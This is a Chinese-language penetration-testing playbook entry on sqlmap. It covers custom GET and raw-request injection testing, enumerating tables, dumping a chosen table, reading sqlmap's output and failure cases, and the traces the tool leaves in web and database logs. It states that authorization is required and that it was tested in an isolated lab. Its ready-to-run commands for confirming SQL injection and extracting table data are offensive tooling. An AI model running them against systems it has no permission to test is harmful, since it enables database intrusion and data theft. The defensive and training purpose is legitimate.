# sqlmap 请求定制与注入点确认（R-WEB-26）

- 服务：HTTP/Web 应用 ｜ 端口：`<PORT>` ｜ 动作：定制 URL 或原始请求并确认 SQL 注入点 ｜ 工具：`sqlmap` ｜ 适用系统与版本：sqlmap 1.10.10#stable（Linux） ｜ 前提：获得授权；目标存在可控参数并已保存基线响应 ｜ 占位符：`<TARGET_IP>`、`<PORT>`、`<REQ_FILE>`、`<PARAM>`、`<TABLE>`、`<OUTPUT_DIR>` ｜ 证据状态：靶场实测

## 直接 URL、请求头与并发控制

`sqlmap -u "http://<TARGET_IP>:<PORT>/sqli?id=1" --batch --headers="X-Lab: 1" --random-agent --level=2 --risk=1 --threads=2 --delay=0 --flush-session --dbs --output-dir=<OUTPUT_DIR>`
条件：需要从单个 GET 参数开始探测，并附带自定义请求头、随机 User-Agent、限速和线程控制时使用。
作用：`-u` 指定入口，`--headers` 附加业务或实验头，`--random-agent` 随机化 UA，`--level`/`--risk` 控制测试范围和风险，`--threads`/`--delay` 控制并发与间隔，`--flush-session` 清空旧会话后重新确认注入点。
`sqlmap -u "http://<TARGET_IP>:<PORT>/sqli?id=1" --batch --technique=U --level=1 --risk=1 --tables`
条件：已确认存在可用的 UNION 注入，并希望枚举表名时使用。
作用：`--technique=U` 只使用 UNION 查询，`--tables` 列出后端表；SQLite 后端不支持像 MySQL 那样枚举数据库列表，应改用表枚举或直接查询。

## 原始请求文件与参数指定

`sqlmap -r <REQ_FILE> -p <PARAM> --batch --level=2 --risk=1 --technique=BU --threads=2 --random-agent --dbs`
条件：请求包含特殊头、Cookie、POST body 或需要固定原始路径与方法时使用；`<REQ_FILE>` 为包含请求行、Host 头和空行的原始 HTTP 请求文件。
作用：`-r` 从文件读取完整请求，`-p` 明确注入参数，`--technique=BU` 同时尝试布尔盲注与 UNION，避免只依赖 URL 拼接时丢失上下文。
`sqlmap -u "http://<TARGET_IP>:<PORT>/sqli?id=1" --batch --technique=U --level=1 --risk=1 --dump -T <TABLE>`
条件：表名已确认，且需要对授权靶场的指定表做最小化导出时使用。
作用：`--dump -T <TABLE>` 只提取目标表数据，避免无范围地倾倒整个数据库；导出文件写入本地输出目录并保留请求日志。

## 预期输出与失败分支

- 命中时输出 `sqlmap identified the following injection point(s)`，下接 `Parameter: id (GET)`、`Type: UNION query`、`Title: Generic UNION query (NULL) - 1 column` 等字段；`--tables` 可看到表清单，`--dump -T` 可看到列值。
- 后端为 SQLite 时，`--dbs` 会提示 `on SQLite it is not possible to enumerate databases (use only '--tables')`；这不是“没有注入”，应改跑 `--tables` 或指定表查询。
- 未命中时通常没有 injection point 输出，仍可能以 0 退出；不要把退出码当作唯一判据，应检查 `sqlmap identified`、请求日志和响应差异。`--batch` 会采用默认选择，测试目标需要先确认不会触发破坏性查询。
- `--headers` 的冒号分隔值必须整体加引号；`-r` 请求文件要保留 CRLF/LF 和末尾空行，否则可能出现参数丢失或请求行解析错误。

## 对应检测观测

- Web 访问日志会看到同一参数的高频探测请求、`UNION`/布尔/错误载荷、随机 User-Agent 与 `--headers` 指定的头；`--threads` 会改变并发峰值。
- WAF 或反向代理可能记录 `sqlmap` 默认 UA、编码后的单引号、注释符和重复请求；使用 `--random-agent` 不会隐藏请求模式本身。
- 数据库审计或错误日志可能出现 SQL 语法错误、联合查询字段数不匹配和表名探测；`--flush-session` 只清理本地会话，不清除目标日志。

## 来源与许可

- 项目自行补写，MIT 许可；在 Kali GNU/Linux Rolling（WSL2）本地授权隔离靶场用 sqlmap 1.10.10#stable 实测，参数按 `sqlmap -hh` 与本地运行结果核对；sqlmap 为 GPLv2 许可（以项目仓库为准）。
